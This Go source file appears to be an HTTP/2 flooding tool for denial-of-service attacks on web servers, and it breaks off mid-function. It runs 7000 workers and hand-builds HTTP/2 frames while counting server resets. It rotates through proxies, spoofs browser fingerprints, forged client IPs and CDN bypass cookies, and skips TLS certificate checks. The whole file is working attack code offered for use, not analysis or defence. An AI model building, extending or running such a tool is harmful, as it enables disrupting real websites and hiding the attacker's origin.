package main

import (
	"bufio"
	"bytes"
	"context"
	"crypto/tls"
	"encoding/base64"
	"encoding/binary"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/url"
	"os"
	"os/signal"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const (
	HAPUS          = "\033[0m"
	MERAH          = "\033[31m"
	IJO            = "\033[32m"
	PUTIH          = "\033[37m"
	CANDY          = "\033[91m"
	PUCAT          = "\033[38;5;203m"
	PUNYAMU        = "\033[38;5;204m"
	PUNYA_LU_PUCAT = "\033[38;5;218m"
	MASA_DEPAN_NYA = "\033[97m"
)

const (
	Workers     = 7000
	BatchSize   = 20
	MaxStreamID = 1<<31 - 1
	DialTimeout = 2 * time.Second
	MaxRetries  = 2

	MaxPendingQueue = BatchSize * 3
	MaxLogSeenKeys  = 1024
	DrainBufSize    = 16384
)

var (
	statOpen   int64
	statFail   int64
	statGOAWAY int64
	statRST    int64
)

var (
	logMu       sync.Mutex
	logSeenOnce = make(map[string]bool)
)

func logOnce(key, format string, args ...interface{}) {
	logMu.Lock()
	if logSeenOnce[key] {
		logMu.Unlock()
		return
	}
	if len(logSeenOnce) < MaxLogSeenKeys {
		logSeenOnce[key] = true
	}
	logMu.Unlock()
	fmt.Fprintf(os.Stderr, format+"\n", args...)
}

var (
	globalRandMu sync.Mutex
	globalRand   = rand.New(rand.NewSource(time.Now().UnixNano()))
)

func globalIntn(n int) int {
	if n <= 0 {
		return 0
	}
	globalRandMu.Lock()
	v := globalRand.Intn(n)
	globalRandMu.Unlock()
	return v
}

var h2ErrNames = map[uint32]string{
	0x0: "NO_ERROR",
	0x1: "PROTOCOL_ERROR",
	0x2: "INTERNAL_ERROR",
	0x3: "FLOW_CONTROL_ERROR",
	0x4: "SETTINGS_TIMEOUT",
	0x5: "STREAM_CLOSED",
	0x6: "FRAME_SIZE_ERROR",
	0x7: "REFUSED_STREAM",
	0x8: "CANCEL",
	0x9: "COMPRESSION_ERROR",
	0xa: "CONNECT_ERROR",
	0xb: "ENHANCE_YOUR_CALM",
	0xc: "INADEQUATE_SECURITY",
	0xd: "HTTP_1_1_REQUIRED",
}

func h2ErrName(code uint32) string {
	if s, ok := h2ErrNames[code]; ok {
		return s
	}
	return fmt.Sprintf("0x%x", code)
}

type BPF struct {
	UA          string
	Accept      string
	Lang        string
	Encoding    string
	SecChUa     string
	SecChUaMov  string
	SecChUaPlat string
	DNT         string
}

var PFS = []BPF{
	{
		UA:          "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
		Accept:      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
		Lang:        "en-US,en;q=0.9",
		Encoding:    "gzip, deflate, br",
		SecChUa:     `"Chromium";v="144", "Google Chrome";v="144", "Not?A_Brand";v="99"`,
		SecChUaMov:  "?0",
		SecChUaPlat: "Windows",
	},
	{
		UA:          "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
		Accept:      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
		Lang:        "en-US,en;q=0.9",
		Encoding:    "gzip, deflate, br",
		SecChUa:     `"Chromium";v="143", "Google Chrome";v="143", "Not?A_Brand";v="99"`,
		SecChUaMov:  "?0",
		SecChUaPlat: "macOS",
	},
	{
		UA:          "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36 Edg/145.0.0.0",
		Accept:      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
		Lang:        "en-US,en;q=0.9",
		Encoding:    "gzip, deflate, br",
		SecChUa:     `"Chromium";v="145", "Microsoft Edge";v="145", "Not?A_Brand";v="99"`,
		SecChUaMov:  "?0",
		SecChUaPlat: "Windows",
	},
	{
		UA:          "Mozilla/5.0 (Linux; Android 15; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Mobile Safari/537.36",
		Accept:      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
		Lang:        "en-US,en;q=0.9",
		Encoding:    "gzip, deflate, br",
		SecChUa:     `"Chromium";v="146", "Google Chrome";v="146", "Not?A_Brand";v="99"`,
		SecChUaMov:  "?1",
		SecChUaPlat: "Android",
	},
	{
		UA:       "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
		Accept:   "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
		Lang:     "en-US,en;q=0.9",
		Encoding: "gzip, deflate, br",
		DNT:      "1",
	},
}

var CBP = []string{"_", "cb", "rnd", "ts", "cache", "v", "ver", "t", "q", "s", "page", "id", "rand", "random"}
var COOKIES = []string{"session", "__cfduid", "_ga", "_gid", "visitor", "token", "cf_clearance", "__cf_bm"}

type headerItem struct {
	name, value string
}

type supportedHeaders struct {
	OriginalURL   bool
	ForwardedHost bool
	RequestID     bool
	CDNLoop       bool
	CFConnecting  bool
	TrueClientIP  bool
}

type probeConfig struct {
	MaxPath        int
	MaxHeader      int
	Supported      supportedHeaders
	HTTPVersion    string
	ValidOrigins   []string
	ValidUAs       []string
	ValidReferers  []string
	ValidEncodings []string
	ValidCache     []string
}

var ifModifiedSince = time.Now().AddDate(-1, 0, 0).Format(time.RFC1123)

var proxyPool []*url.URL
var defaultProxyScheme = "http"

func init() {
	runtime.GOMAXPROCS(runtime.NumCPU())
}

func closeOnCancel(ctx context.Context, c io.Closer) func() {
	done := make(chan struct{})
	go func() {
		select {
		case <-ctx.Done():
			c.Close()
		case <-done:
		}
	}()
	return func() {
		close(done)
	}
}

func loadProxies() {
	file, err := os.Open("proxy.txt")
	if err != nil {
		return
	}
	defer file.Close()
	scanner := bufio.NewScanner(file)
	for scanner.Scan() {
		line := strings.TrimSpace(scanner.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		if !strings.Contains(line, "://") {
			line = defaultProxyScheme + "://" + line
		}
		if u, err := url.Parse(line); err == nil && u.Host != "" {
			proxyPool = append(proxyPool, u)
		}
	}
}

func pickProxy(rng *rand.Rand) *url.URL {
	if len(proxyPool) == 0 {
		return nil
	}
	return proxyPool[rng.Intn(len(proxyPool))]
}

func RST(rng *rand.Rand, length int) string {
	const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	b := make([]byte, length)
	for i := range b {
		b[i] = chars[rng.Intn(len(chars))]
	}
	return string(b)
}

func fakeIP(rng *rand.Rand) string {
	return fmt.Sprintf("%d.%d.%d.%d", rng.Intn(256), rng.Intn(256), rng.Intn(256), rng.Intn(256))
}

type huffCode struct {
	code uint32
	bits uint8
}

var huffmanTable = [257]huffCode{
	{0x1ff8, 13}, {0x7fffd8, 23}, {0xfffffe2, 28}, {0xfffffe3, 28},
	{0xfffffe4, 28}, {0xfffffe5, 28}, {0xfffffe6, 28}, {0xfffffe7, 28},
	{0xfffffe8, 28}, {0xffffea, 24}, {0x3ffffffc, 30}, {0xfffffe9, 28},
	{0xfffffea, 28}, {0x3ffffffd, 30}, {0xfffffeb, 28}, {0xfffffec, 28},
	{0xfffffed, 28}, {0xfffffee, 28}, {0xfffffef, 28}, {0xffffff0, 28},
	{0xffffff1, 28}, {0xffffff2, 28}, {0x3ffffffe, 30}, {0xffffff3, 28},
	{0xffffff4, 28}, {0xffffff5, 28}, {0xffffff6, 28}, {0xffffff7, 28},
	{0xffffff8, 28}, {0xffffff9, 28}, {0xffffffa, 28}, {0xffffffb, 28},
	{0x14, 6}, {0x3f8, 10}, {0x3f9, 10}, {0xffa, 12},
	{0x1ff9, 13}, {0x15, 6}, {0xf8, 8}, {0x7fa, 11},
	{0x3fa, 10}, {0x3fb, 10}, {0xf9, 8}, {0x7fb, 11},
	{0xfa, 8}, {0x16, 6}, {0x17, 6}, {0x18, 6},
	{0x0, 5}, {0x1, 5}, {0x2, 5}, {0x19, 6},
	{0x1a, 6}, {0x1b, 6}, {0x1c, 6}, {0x1d, 6},
	{0x1e, 6}, {0x1f, 6}, {0x5c, 7}, {0xfb, 8},
	{0x7ffc, 15}, {0x20, 6}, {0xffb, 12}, {0x3fc, 10},
	{0x1ffa, 13}, {0x21, 6}, {0x5d, 7}, {0x5e, 7},
	{0x5f, 7}, {0x60, 7}, {0x61, 7}, {0x62, 7},
	{0x63, 7}, {0x64, 7}, {0x65, 7}, {0x66, 7},
	{0x67, 7}, {0x68, 7}, {0x69, 7}, {0x6a, 7},
	{0x6b, 7}, {0x6c, 7}, {0x6d, 7}, {0x6e, 7},
	{0x6f, 7}, {0x70, 7}, {0x71, 7}, {0x72, 7},
	{0xfc, 8}, {0x73, 7}, {0xfd, 8}, {0x1ffb, 13},
	{0x7fff0, 19}, {0x1ffc, 13}, {0x3ffc, 14}, {0x22, 6},
	{0x7ffd, 15}, {0x3, 5}, {0x23, 6}, {0x4, 5},
	{0x24, 6}, {0x5, 5}, {0x25, 6}, {0x26, 6},
	{0x27, 6}, {0x6, 5}, {0x74, 7}, {0x75, 7},
	{0x28, 6}, {0x29, 6}, {0x2a, 6}, {0x7, 5},
	{0x2b, 6}, {0x76, 7}, {0x2c, 6}, {0x8, 5},
	{0x9, 5}, {0x2d, 6}, {0x77, 7}, {0x78, 7},
	{0x79, 7}, {0x7a, 7}, {0x7b, 7}, {0x7ffe, 15},
	{0x7fc, 11}, {0x3ffd, 14}, {0x1ffd, 13}, {0xffffffc, 28},
	{0xfffe6, 20}, {0x3fffd2, 22}, {0xfffe7, 20}, {0xfffe8, 20},
	{0x3fffd3, 22}, {0x3fffd4, 22}, {0x3fffd5, 22}, {0x7fffd9, 23},
	{0x3fffd6, 22}, {0x7fffda, 23}, {0x7fffdb, 23}, {0x7fffdc, 23},
	{0x7fffdd, 23}, {0x7fffde, 23}, {0xffffeb, 24}, {0x7fffdf, 23},
	{0xffffec, 24}, {0xffffed, 24}, {0x3fffd7, 22}, {0x7fffe0, 23},
	{0xffffee, 24}, {0x7fffe1, 23}, {0x7fffe2, 23}, {0x7fffe3, 23},
	{0x7fffe4, 23}, {0x1fffdc, 21}, {0x3fffd8, 22}, {0x7fffe5, 23},
	{0x3fffd9, 22}, {0x7fffe6, 23}, {0x7fffe7, 23}, {0xffffef, 24},
	{0x3fffda, 22}, {0x1fffdd, 21}, {0xfffe9, 20}, {0x3fffdb, 22},
	{0x3fffdc, 22}, {0x7fffe8, 23}, {0x7fffe9, 23}, {0x1fffde, 21},
	{0x7fffea, 23}, {0x3fffdd, 22}, {0x3fffde, 22}, {0xfffff0, 24},
	{0x1fffdf, 21}, {0x3fffdf, 22}, {0x7fffeb, 23}, {0x7fffec, 23},
	{0x1fffe0, 21}, {0x1fffe1, 21}, {0x3fffe0, 22}, {0x1fffe2, 21},
	{0x7fffed, 23}, {0x3fffe1, 22}, {0x7fffee, 23}, {0x7fffef, 23},
	{0xfffea, 20}, {0x3fffe2, 22}, {0x3fffe3, 22}, {0x3fffe4, 22},
	{0x7ffff0, 23}, {0x3fffe5, 22}, {0x3fffe6, 22}, {0x7ffff1, 23},
	{0x3ffffe0, 26}, {0x3ffffe1, 26}, {0xfffeb, 20}, {0x7fff1, 19},
	{0x3fffe7, 22}, {0x7ffff2, 23}, {0x3fffe8, 22}, {0x1ffffec, 25},
	{0x3ffffe2, 26}, {0x3ffffe3, 26}, {0x3ffffe4, 26}, {0x7ffffde, 27},
	{0x7ffffdf, 27}, {0x3ffffe5, 26}, {0xfffff1, 24}, {0x1ffffed, 25},
	{0x7fff2, 19}, {0x1fffe3, 21}, {0x3ffffe6, 26}, {0x7ffffe0, 27},
	{0x7ffffe1, 27}, {0x3ffffe7, 26}, {0x7ffffe2, 27}, {0xfffff2, 24},
	{0x1fffe4, 21}, {0x1fffe5, 21}, {0x3ffffe8, 26}, {0x3ffffe9, 26},
	{0xffffffd, 28}, {0x7ffffe3, 27}, {0x7ffffe4, 27}, {0x7ffffe5, 27},
	{0xfffec, 20}, {0xfffff3, 24}, {0xfffed, 20}, {0x1fffe6, 21},
	{0x3fffe9, 22}, {0x1fffe7, 21}, {0x1fffe8, 21}, {0x7ffff3, 23},
	{0x3fffea, 22}, {0x3fffeb, 22}, {0x1ffffee, 25}, {0x1ffffef, 25},
	{0xfffff4, 24}, {0xfffff5, 24}, {0x3ffffea, 26}, {0x7ffff4, 23},
	{0x3ffffeb, 26}, {0x7ffffe6, 27}, {0x3ffffec, 26}, {0x3ffffed, 26},
	{0x7ffffe7, 27}, {0x7ffffe8, 27}, {0x7ffffe9, 27}, {0x7ffffea, 27},
	{0x7ffffeb, 27}, {0xffffffe, 28}, {0x7ffffec, 27}, {0x7ffffed, 27},
	{0x7ffffee, 27}, {0x7ffffef, 27}, {0x7fffff0, 27}, {0x3ffffee, 26},
	{0x3fffffff, 30},
}

func huffmanEncode(s string) []byte {
	var out []byte
	var bits uint64
	var nbits uint
	for i := 0; i < len(s); i++ {
		h := huffmanTable[s[i]]
		bits = (bits << h.bits) | uint64(h.code)
		nbits += uint(h.bits)
		for nbits >= 8 {
			nbits -= 8
			out = append(out, byte(bits>>nbits))
		}
	}
	if nbits > 0 {
		pad := 8 - nbits
		bits = (bits << pad) | ((uint64(1) << pad) - 1)
		out = append(out, byte(bits))
	}
	return out
}

type HpackEncoder struct {
	static  [][2]string
	dyn     [][2]string
	dynSize int
	maxSize int
}

func NewHpackEncoder() *HpackEncoder {
	return &HpackEncoder{
		static: [][2]string{
			{":authority", ""},
			{":method", "GET"},
			{":method", "POST"},
			{":path", "/"},
			{":path", "/index.html"},
			{":scheme", "http"},
			{":scheme", "https"},
			{":status", "200"},
			{":status", "204"},
			{":status", "206"},
			{":status", "304"},
			{":status", "400"},
			{":status", "404"},
			{":status", "500"},
			{"accept-charset", ""},
			{"accept-encoding", "gzip, deflate"},
			{"accept-language", ""},
			{"accept-ranges", ""},
			{"accept", ""},
			{"access-control-allow-origin", ""},
			{"age", ""},
			{"allow", ""},
			{"authorization", ""},
			{"cache-control", ""},
			{"content-disposition", ""},
			{"content-encoding", ""},
			{"content-language", ""},
			{"content-length", ""},
			{"content-location", ""},
			{"content-range", ""},
			{"content-type", ""},
			{"cookie", ""},
			{"date", ""},
			{"etag", ""},
			{"expect", ""},
			{"expires", ""},
			{"from", ""},
			{"host", ""},
			{"if-match", ""},
			{"if-modified-since", ""},
			{"if-none-match", ""},
			{"if-range", ""},
			{"if-unmodified-since", ""},
			{"last-modified", ""},
			{"link", ""},
			{"location", ""},
			{"max-forwards", ""},
			{"proxy-authenticate", ""},
			{"proxy-authorization", ""},
			{"range", ""},
			{"referer", ""},
			{"refresh", ""},
			{"retry-after", ""},
			{"server", ""},
			{"set-cookie", ""},
			{"strict-transport-security", ""},
			{"transfer-encoding", ""},
			{"user-agent", ""},
			{"vary", ""},
			{"via", ""},
			{"www-authenticate", ""},
		},
		maxSize: 4096,
	}
}

func encodeVarInt(v int, buf *bytes.Buffer) {
	for v >= 128 {
		buf.WriteByte(byte((v & 0x7f) | 0x80))
		v >>= 7
	}
	buf.WriteByte(byte(v))
}

func (e *HpackEncoder) encodeString(s string, buf *bytes.Buffer) {
	huff := huffmanEncode(s)
	if len(huff) < len(s) {
		length := len(huff)
		if length < 127 {
			buf.WriteByte(0x80 | byte(length))
		} else {
			buf.WriteByte(0xFF)
			encodeVarInt(length-127, buf)
		}
		buf.Write(huff)
		return
	}
	length := len(s)
	if length < 127 {
		buf.WriteByte(byte(length))
	} else {
		buf.WriteByte(0x7F)
		encodeVarInt(length-127, buf)
	}
	buf.WriteString(s)
}

func (e *HpackEncoder) findDynExact(name, value string) int {
	for i, entry := range e.dyn {
		if entry[0] == name && entry[1] == value {
			return 62 + i
		}
	}
	return 0
}

func (e *HpackEncoder) findDynName(name string) int {
	for i, entry := range e.dyn {
		if entry[0] == name {
			return 62 + i
		}
	}
	return 0
}

func (e *HpackEncoder) findStaticExact(name, value string) int {
	for i, entry := range e.static {
		if entry[0] == name && entry[1] == value {
			return i + 1
		}
	}
	return 0
}

func (e *HpackEncoder) findStaticName(name string) int {
	for i, entry := range e.static {
		if entry[0] == name {
			return i + 1
		}
	}
	return 0
}

func (e *HpackEncoder) addDyn(name, value string) {
	if e.maxSize <= 0 {
		return
	}
	sz := len(name) + len(value) + 32
	if sz > e.maxSize {
		return
	}
	for e.dynSize+sz > e.maxSize && len(e.dyn) > 0 {
		last := e.dyn[len(e.dyn)-1]
		e.dynSize -= len(last[0]) + len(last[1]) + 32
		e.dyn = e.dyn[:len(e.dyn)-1]
	}
	e.dyn = append([][2]string{{name, value}}, e.dyn...)
	e.dynSize += sz
}

func (e *HpackEncoder) shouldIndex(name, value string) bool {
	if e.maxSize <= 0 {
		return false
	}
	switch name {
	case "cookie", "if-none-match", "range":
		return false
	case ":path":
		return len(value) < 32
	}
	return true
}

func encodeIndexed(idx int, buf *bytes.Buffer) {
	if idx < 127 {
		buf.WriteByte(0x80 | byte(idx))
	} else {
		buf.WriteByte(0xFF)
		encodeVarInt(idx-127, buf)
	}
}

func (e *HpackEncoder) EncodeHeader(name, value string, buf *bytes.Buffer) {
	if idx := e.findDynExact(name, value); idx > 0 {
		encodeIndexed(idx, buf)
		return
	}
	if idx := e.findStaticExact(name, value); idx > 0 {
		encodeIndexed(idx, buf)
		return
	}

	nameIdx := e.findStaticName(name)
	if nameIdx == 0 {
		nameIdx = e.findDynName(name)
	}

	if e.shouldIndex(name, value) {
		if nameIdx > 0 && nameIdx < 63 {
			buf.WriteByte(0x40 | byte(nameIdx))
		} else if nameIdx > 0 {
			buf.WriteByte(0x7F)
			encodeVarInt(nameIdx-63, buf)
		} else {
			buf.WriteByte(0x40)
			e.encodeString(name, buf)
		}
		e.encodeString(value, buf)
		e.addDyn(name, value)
	} else {
		if nameIdx > 0 && nameIdx < 15 {
			buf.WriteByte(byte(nameIdx))
		} else if nameIdx > 0 {
			buf.WriteByte(0x0F)
			encodeVarInt(nameIdx-15, buf)
		} else {
			buf.WriteByte(0x00)
			e.encodeString(name, buf)
		}
		e.encodeString(value, buf)
	}
}

func (e *HpackEncoder) EncodeHeaders(headers []headerItem, buf *bytes.Buffer) {
	for _, h := range headers {
		e.EncodeHeader(h.name, h.value, buf)
	}
}

var preface = []byte("PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n")
var settingsAck = []byte{0x00, 0x00, 0x00, 0x04, 0x01, 0x00, 0x00, 0x00, 0x00}

func buildSettings(pairs [][2]uint32) []byte {
	length := len(pairs) * 6
	buf := make([]byte, 0, 9+length)
	buf = append(buf,
		byte(length>>16), byte(length>>8), byte(length),
		0x04, 0x00, 0x00, 0x00, 0x00, 0x00,
	)
	for _, kv := range pairs {
		buf = append(buf,
			byte(kv[0]>>8), byte(kv[0]),
			byte(kv[1]>>24), byte(kv[1]>>16), byte(kv[1]>>8), byte(kv[1]),
		)
	}
	return buf
}

var settingsFrm = buildSettings([][2]uint32{{0x02, 0}})

func buildWindowUpdate(streamID, increment uint32) []byte {
	var buf [13]byte
	binary.BigEndian.PutUint32(buf[0:4], uint32(4)<<8|0x08)
	buf[4] = 0x00
	binary.BigEndian.PutUint32(buf[5:9], streamID)
	binary.BigEndian.PutUint32(buf[9:13], increment)
	return buf[:]
}

var connWindowUpdate = buildWindowUpdate(0, 0x3FFF0000)

func buildHeadersFrame(streamID uint32, payload []byte, buf *bytes.Buffer) {
	var hdr [9]byte
	n := uint32(len(payload))
	hdr[0] = byte(n >> 16)
	hdr[1] = byte(n >> 8)
	hdr[2] = byte(n)
	hdr[3] = 0x01
	hdr[4] = 0x05
	hdr[5] = byte(streamID >> 24 & 0x7f)
	hdr[6] = byte(streamID >> 16)
	hdr[7] = byte(streamID >> 8)
	hdr[8] = byte(streamID)
	buf.Write(hdr[:])
	buf.Write(payload)
}

func buildHeadersFrameSafe(streamID uint32, payload []byte, buf *bytes.Buffer, maxFrameSize uint32) {
	if maxFrameSize == 0 || maxFrameSize > 16777215 {
		maxFrameSize = 16384
	}
	if uint32(len(payload)) <= maxFrameSize {
		buildHeadersFrame(streamID, payload, buf)
		return
	}

	offset := 0
	first := true
	for offset < len(payload) {
		end := offset + int(maxFrameSize)
		if end > len(payload) {
			end = len(payload)
		}
		chunk := payload[offset:end]
		isLast := end == len(payload)

		var hdr [9]byte
		n := uint32(len(chunk))
		hdr[0] = byte(n >> 16)
		hdr[1] = byte(n >> 8)
		hdr[2] = byte(n)
		if first {
			hdr[3] = 0x01
			flags := byte(0x01)
			if isLast {
				flags |= 0x04
			}
			hdr[4] = flags
		} else {
			hdr[3] = 0x09
			flags := byte(0)
			if isLast {
				flags |= 0x04
			}
			hdr[4] = flags
		}
		hdr[5] = byte(streamID >> 24 & 0x7f)
		hdr[6] = byte(streamID >> 16)
		hdr[7] = byte(streamID >> 8)
		hdr[8] = byte(streamID)
		buf.Write(hdr[:])
		buf.Write(chunk)

		offset = end
		first = false
	}
}

type bufferedConn struct {
	net.Conn
	reader *bufio.Reader
}

func (b *bufferedConn) Read(p []byte) (int, error) { return b.reader.Read(p) }

func dialProxyContext(ctx context.Context, proxy *url.URL, targetHost, targetPort string) (net.Conn, error) {
	proxyHost := proxy.Hostname()
	proxyPort := proxy.Port()
	scheme := strings.ToLower(proxy.Scheme)
	if proxyPort == "" {
		switch scheme {
		case "https":
			proxyPort = "443"
		case "socks5", "socks5h":
			proxyPort = "1080"
		default:
			proxyPort = "8080"
		}
	}
	proxyAddr := net.JoinHostPort(proxyHost, proxyPort)
	dialer := net.Dialer{Timeout: DialTimeout}
	raw, err := dialer.DialContext(ctx, "tcp", proxyAddr)
	if err != nil {
		return nil, err
	}
	if tcp, ok := raw.(*net.TCPConn); ok {
		tcp.SetNoDelay(true)
	}

	disarm := closeOnCancel(ctx, raw)
	defer disarm()

	raw.SetDeadline(time.Now().Add(4 * time.Second))

	if scheme == "socks5" || scheme == "socks5h" {
		if err := socks5Handshake(raw, targetHost, targetPort, proxy); err != nil {
			raw.Close()
			return nil, err
		}
		raw.SetDeadline(time.Time{})
		return raw, nil
	}

	var auth string
	if proxy.User != nil {
		user := proxy.User.Username()
		pass, _ := proxy.User.Password()
		creds := base64.StdEncoding.EncodeToString([]byte(user + ":" + pass))
		auth = "Proxy-Authorization: Basic " + creds + "\r\n"
	}

	connectReq := fmt.Sprintf("CONNECT %s:%s HTTP/1.1\r\nHost: %s:%s\r\n%s\r\n",
		targetHost, targetPort, targetHost, targetPort, auth)
	if _, err := raw.Write([]byte(connectReq)); err != nil {
		raw.Close()
		return nil, err
	}

	reader := bufio.NewReader(raw)
	statusLine, err := reader.ReadString('\n')
	if err != nil {
		raw.Close()
		return nil, err
	}
	trimmed := strings.TrimSpace(statusLine)
	parts := strings.SplitN(trimmed, " ", 3)
	if len(parts) < 2 || parts[1] != "200" {
		raw.Close()
		return nil, fmt.Errorf("proxy CONNECT failed: %s", trimmed)
	}
	for {
		h, err := reader.ReadString('\n')
		if err != nil {
			raw.Close()
			return nil, err
		}
		if h == "\r\n" || h == "\n" {
			break
		}
	}
	raw.SetDeadline(time.Time{})

	if reader.Buffered() > 0 {
		return &bufferedConn{Conn: raw, reader: reader}, nil
	}
	return raw, nil
}

func socks5Handshake(conn net.Conn, host, port string, proxyURL *url.URL) error {
	var user, pass string
	hasAuth := false
	if proxyURL.User != nil {
		user = proxyURL.User.Username()
		pass, _ = proxyURL.User.Password()
		hasAuth = true
	}

	methods := []byte{0x00}
	if hasAuth {
		methods = []byte{0x00, 0x02}
	}
	greeting := append([]byte{0x05, byte(len(methods))}, methods...)
	if _, err := conn.Write(greeting); err != nil {
		return err
	}

	resp := make([]byte, 2)
	if _, err := io.ReadFull(conn, resp); err != nil {
		return err
	}
	if resp[0] != 0x05 {
		return fmt.Errorf("bad socks5 version: %d", resp[0])
	}
	switch resp[1] {
	case 0x00:
	case 0x02:
		if !hasAuth {
			return fmt.Errorf("socks5 auth required but no creds")
		}
		authReq := []byte{0x01, byte(len(user))}
		authReq = append(authReq, []byte(user)...)
		authReq = append(authReq, byte(len(pass)))
		authReq = append(authReq, []byte(pass)...)
		if _, err := conn.Write(authReq); err != nil {
			return err
		}
		authResp := make([]byte, 2)
		if _, err := io.ReadFull(conn, authResp); err != nil {
			return err
		}
		if authResp[1] != 0x00 {
			return fmt.Errorf("socks5 auth rejected")
		}
	case 0xFF:
		return fmt.Errorf("socks5 no acceptable methods")
	default:
		return fmt.Errorf("socks5 unknown method: %d", resp[1])
	}

	portNum, _ := strconv.Atoi(port)
	req := []byte{0x05, 0x01, 0x00, 0x03, byte(len(host))}
	req = append(req, []byte(host)...)
	req = append(req, byte(portNum>>8), byte(portNum))
	if _, err := conn.Write(req); err != nil {
		return err
	}

	hdr := make([]byte, 4)
	if _, err := io.ReadFull(conn, hdr); err != nil {
		return err
	}
	if hdr[0] != 0x05 || hdr[1] != 0x00 {
		return fmt.Errorf("socks5 connect error %d", hdr[1])
	}
	var addrLen int
	switch hdr[3] {
	case 0x01:
		addrLen = 4
	case 0x03:
		lb := make([]byte, 1)
		if _, err := io.ReadFull(conn, lb); err != nil {
			return err
		}
		addrLen = int(lb[0])
	case 0x04:
		addrLen = 16
	default:
		return fmt.Errorf("socks5 bad atyp: %d", hdr[3])
	}
	discard := make([]byte, addrLen+2)
	if _, err := io.ReadFull(conn, discard); err != nil {
		return err
	}
	return nil
}

func dialTLS(ctx context.Context, host string, alpn []string, proxy *url.URL) (*tls.Conn, error) {
	var raw net.Conn
	var err error
	if proxy != nil {
		raw, err = dialProxyContext(ctx, proxy, host, "443")
	} else {
		dialer := net.Dialer{Timeout: DialTimeout}
		raw, err = dialer.DialContext(ctx, "tcp", net.JoinHostPort(host, "443"))
		if err == nil {
			if tcp, ok := raw.(*net.TCPConn); ok {
				tcp.SetNoDelay(true)
			}
		}
	}
	if err != nil {
		return nil, err
	}

	disarm := closeOnCancel(ctx, raw)
	defer disarm()

	cfg := &tls.Config{
		InsecureSkipVerify: true,
		ServerName:         host,
		MinVersion:         tls.VersionTLS12,
		MaxVersion:         tls.VersionTLS13,
		NextProtos:         alpn,
		CipherSuites: []uint16{
			tls.TLS_AES_128_GCM_SHA256,
			tls.TLS_AES_256_GCM_SHA384,
			tls.TLS_CHACHA20_POLY1305_SHA256,
			tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
			tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
		},
	}
	raw.SetDeadline(time.Now().Add(4 * time.Second))
	c := tls.Client(raw, cfg)
	if err := c.Handshake(); err != nil {
		c.Close()
		return nil, err
	}
	raw.SetDeadline(time.Time{})
	return c, nil
}

func dialTLSWithRetry(ctx context.Context, host string, alpn []string, maxAttempts int) (*tls.Conn, error) {
	var lastErr error
	if len(proxyPool) > 0 {
		for i := 0; i < maxAttempts; i++ {
			if ctx.Err() != nil {
				break
			}
			p := proxyPool[globalIntn(len(proxyPool))]
			c, err := dialTLS(ctx, host, alpn, p)
			if err == nil {
				return c, nil
			}
			lastErr = err
		}
		if ctx.Err() == nil {
			c, err := dialTLS(ctx, host, alpn, nil)
			if err == nil {
				return c, nil
			}
			lastErr = err
		}
	} else {
		c, err := dialTLS(ctx, host, alpn, nil)
		if err == nil {
			return c, nil
		}
		lastErr = err
	}
	if lastErr == nil {
		lastErr = fmt.Errorf("all proxy attempts failed")
	}
	return nil, lastErr
}

type probeConn struct {
	conn *tls.Conn
	host string
}

func (p *probeConn) ensure() error {
	if p.conn != nil {
		return nil
	}
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	c, err := dialTLSWithRetry(ctx, p.host, []string{"http/1.1"}, 3)
	if err != nil {
		return err
	}
	p.conn = c
	return nil
}

func (p *probeConn) close() {
	if p.conn != nil {
		p.conn.Close()
		p.conn = nil
	}
}

func (p *probeConn) request(method, path string, headers []headerItem) (int, error) {
	if err := p.ensure(); err != nil {
		return 0, err
	}
	p.conn.SetDeadline(time.Now().Add(8 * time.Second))

	var buf bytes.Buffer
	buf.WriteString(method)
	buf.WriteByte(' ')
	buf.WriteString(path)
	buf.WriteString(" HTTP/1.1\r\n")
	buf.WriteString("host: ")
	buf.WriteString(p.host)
	buf.WriteString("\r\n")
	for _, h := range headers {
		buf.WriteString(h.name)
		buf.WriteString(": ")
		buf.WriteString(h.value)
		buf.WriteString("\r\n")
	}
	buf.WriteString("connection: keep-alive\r\n\r\n")

	if _, err := p.conn.Write(buf.Bytes()); err != nil {
		p.close()
		return 0, err
	}

	reader := bufio.NewReader(p.conn)
	statusLine, err := reader.ReadString('\n')
	if err != nil {
		p.close()
		return 0, err
	}
	line := strings.TrimSpace(statusLine)
	parts := strings.SplitN(line, " ", 3)
	if len(parts) < 2 || !strings.HasPrefix(parts[0], "HTTP/") {
		p.close()
		return 0, fmt.Errorf("bad status: %q", line)
	}
	status, err := strconv.Atoi(parts[1])
	if err != nil {
		p.close()
		return 0, err
	}
	for {
		h, err := reader.ReadString('\n')
		if err != nil {
			p.close()
			return status, nil
		}
		if h == "\r\n" || h == "\n" {
			break
		}
	}
	return status, nil
}

func http1Status(status int) bool {
	return status == 200 || status == 201 || status == 204 ||
		status == 301 || status == 302 || status == 303 || status == 304 ||
		status == 307 || status == 308
}

func PMP(host, path string) int {
	pc := &probeConn{host: host}
	defer pc.close()
